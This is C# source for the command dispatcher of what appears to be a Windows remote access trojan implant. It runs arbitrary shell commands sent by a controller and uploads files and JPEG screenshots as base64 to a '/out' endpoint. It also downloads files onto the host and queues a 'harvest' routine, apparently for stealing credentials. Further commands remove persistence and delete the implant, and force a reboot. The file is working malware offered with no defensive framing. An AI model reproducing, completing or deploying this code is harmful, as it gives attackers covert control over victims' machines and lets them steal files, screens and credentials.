// Dispatch table. Each op returns text; ops with a blob also name a file.
using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO;
using System.Text;
using System.Text.RegularExpressions;

struct T {
    public long Id;
    public string Op;
    public string Arg;
    public string Out;
    public byte[] Blob;
    public string Name;
    public bool Err;

    static readonly Regex Obj = new Regex(@"\{[^{}]*\}", RegexOptions.Compiled);
    static string Field(string s, string k) {
        Match m = Regex.Match(s, "\"" + k + "\"\\s*:\\s*(\"((?:[^\"\\\\]|\\\\.)*)\"|null|\\d+)");
        if (!m.Success) return null;
        if (m.Groups[2].Success)
            return Regex.Unescape(m.Groups[2].Value);
        string v = m.Groups[1].Value;
        return v == "null" ? null : v;
    }

    public static List<T> Parse(string json) {
        List<T> list = new List<T>();
        if (json == null) return list;
        foreach (Match m in Obj.Matches(json)) {
            string s = m.Value;
            long id;
            if (!long.TryParse(Field(s, "id"), out id)) continue;
            list.Add(new T { Id = id, Op = Field(s, "op"), Arg = Field(s, "arg") });
        }
        return list;
    }

    public static void Run(T t) {
        try {
            switch ((t.Op ?? "").ToLowerInvariant()) {
                case "shell":   Shell(ref t); break;
                case "ls":      Ls(ref t); break;
                case "get":     Get(ref t); break;
                case "put":     Put(ref t); break;
                case "shot":    Shot(ref t); break;
                case "harvest": t.Out = "harvest queued"; M.Harvest(); break;
                case "sleep":   SleepOp(ref t); break;
                case "die":     Die(ref t); break;
                case "reboot":  Shutdown(ref t); break;
                default:        t.Out = "unknown op: " + t.Op; t.Err = true; break;
            }
        } catch (Exception e) {
            t.Out = e.GetType().Name + ": " + e.Message;
            t.Err = true;
        }
        Report(t);
    }

    static void Report(T t) {
        StringBuilder sb = new StringBuilder();
        sb.Append("{\"id\":").Append(t.Id)
          .Append(",\"mid\":\"").Append(Json.C.Mid).Append('"');
        if (t.Err) sb.Append(",\"err\":1");
        if (t.Out != null) sb.Append(",\"out\":").Append(Quote(t.Out));
        if (t.Blob != null) {
            sb.Append(",\"name\":").Append(Quote(t.Name ?? "out.bin"));
            sb.Append(",\"blob\":\"").Append(Convert.ToBase64String(t.Blob)).Append('"');
        }
        sb.Append('}');
        Json.H.Json("/out", sb.ToString());
    }

    static string Quote(string s) {
        StringBuilder b = new StringBuilder("\"");
        foreach (char c in s) {
            if (c == '"' || c == '\\') b.Append('\\').Append(c);
            else if (c == '\n') b.Append("\\n");
            else if (c == '\r') b.Append("\\r");
            else if (c == '\t') b.Append("\\t");
            else if (c < 32) b.Append(' ');
            else b.Append(c);
        }
        return b.Append('"').ToString();
    }

    static string Sh(string cmd, int ms) {
        try {
            ProcessStartInfo p = new ProcessStartInfo("cmd.exe", "/c " + cmd);
            p.RedirectStandardOutput = true; p.RedirectStandardError = true;
            p.UseShellExecute = false; p.CreateNoWindow = true;
            p.StandardOutputEncoding = Encoding.UTF8; p.StandardErrorEncoding = Encoding.UTF8;
            using (Process x = Process.Start(p)) {
                StringBuilder o = new StringBuilder();
                x.OutputDataReceived += delegate(object s, DataReceivedEventArgs e) { if (e.Data != null) lock (o) o.AppendLine(e.Data); };
                x.ErrorDataReceived  += delegate(object s, DataReceivedEventArgs e) { if (e.Data != null) lock (o) o.AppendLine(e.Data); };
                x.BeginOutputReadLine(); x.BeginErrorReadLine();
                x.WaitForExit(ms);
                try { if (!x.HasExited) x.Kill(); } catch { }
                lock (o) return o.ToString();
            }
        } catch (Exception e) { return e.Message; }
    }

    static void Shell(ref T t) {
        if (string.IsNullOrEmpty(t.Arg)) { t.Out = "arg required"; t.Err = true; return; }
        t.Out = Sh(t.Arg, Json.C.ShellMs);
        if (t.Out.Length == 0) t.Out = "(no output)";
    }

    static void Ls(ref T t) {
        string p = string.IsNullOrEmpty(t.Arg) ? Environment.GetFolderPath(Environment.SpecialFolder.UserProfile) : t.Arg;
        StringBuilder o = new StringBuilder();
        try {
            DirectoryInfo d = new DirectoryInfo(p);
            o.AppendLine(d.FullName);
            foreach (DirectoryInfo x in d.GetDirectories()) o.AppendLine("<DIR>  " + x.Name);
            foreach (FileInfo f in d.GetFiles()) o.AppendLine(f.Length.ToString().PadLeft(10) + "  " + f.Name);
        } catch (Exception e) { t.Err = true; o.Append(e.Message); }
        t.Out = o.ToString();
    }

    static void Get(ref T t) {
        if (string.IsNullOrEmpty(t.Arg) || !File.Exists(t.Arg)) { t.Out = "not found"; t.Err = true; return; }
        FileInfo f = new FileInfo(t.Arg);
        if (f.Length > 24 * 1024 * 1024) { t.Out = "too big: " + f.Length; t.Err = true; return; }
        t.Blob = File.ReadAllBytes(t.Arg);
        t.Name = f.Name;
        t.Out = f.Length + " bytes";
    }

    static void Put(ref T t) {
        string[] parts = (t.Arg ?? "").Split('|');
        if (parts.Length < 2) { t.Out = "arg = remotePath|localPath"; t.Err = true; return; }
        byte[] b = Json.H.Get("/file?p=" + Uri.EscapeDataString(parts[0]));
        if (b == null) { t.Out = "fetch failed"; t.Err = true; return; }
        string dir = Path.GetDirectoryName(parts[1]);
        if (!string.IsNullOrEmpty(dir)) Directory.CreateDirectory(dir);
        File.WriteAllBytes(parts[1], b);
        t.Out = b.Length + " bytes -> " + parts[1];
    }

    static void Shot(ref T t) {
        Rectangle r = System.Windows.Forms.SystemInformation.VirtualScreen;
        using (Bitmap bmp = new Bitmap(r.Width, r.Height))
        using (Graphics g = Graphics.FromImage(bmp)) {
            g.CopyFromScreen(r.Left, r.Top, 0, 0, r.Size);
            using (MemoryStream ms = new MemoryStream()) {
                bmp.Save(ms, ImageFormat.Jpeg);
                t.Blob = ms.ToArray();
            }
        }
        t.Name = "screen-" + DateTime.Now.ToString("HHmmss") + ".jpg";
        t.Out = r.Width + "x" + r.Height;
    }

    static void SleepOp(ref T t) {
        int ms;
        if (!int.TryParse(t.Arg, out ms) || ms < 5000) { t.Out = "arg = ms >= 5000"; t.Err = true; return; }
        Json.C.Sleep = ms;
        t.Out = "sleep = " + Json.C.Sleep;
    }

    static void Die(ref T t) {
        t.Out = "uninstalled, exiting";
        Report(t);
        Persist.Remove();
        try {
            string self = Persist.Self();
            string dir = Path.GetDirectoryName(self);
            ProcessStartInfo p = new ProcessStartInfo("cmd.exe",
                "/c ping -n 4 127.0.0.1 >nul & del /f /q \"" + self + "\" & del /f /q \"" +
                dir + "\\implant.dll\" \"" + dir + "\\SQLite.Interop.dll\" 2>nul & rmdir \"" + dir + "\" 2>nul");
            p.UseShellExecute = false; p.CreateNoWindow = true; p.WindowStyle = ProcessWindowStyle.Hidden;
            Process.Start(p);
        } catch { }
        Environment.Exit(0);
    }

    static void Shutdown(ref T t) {
        t.Out = "rebooting";
        Sh("shutdown /r /t 5", 8000);
    }
}
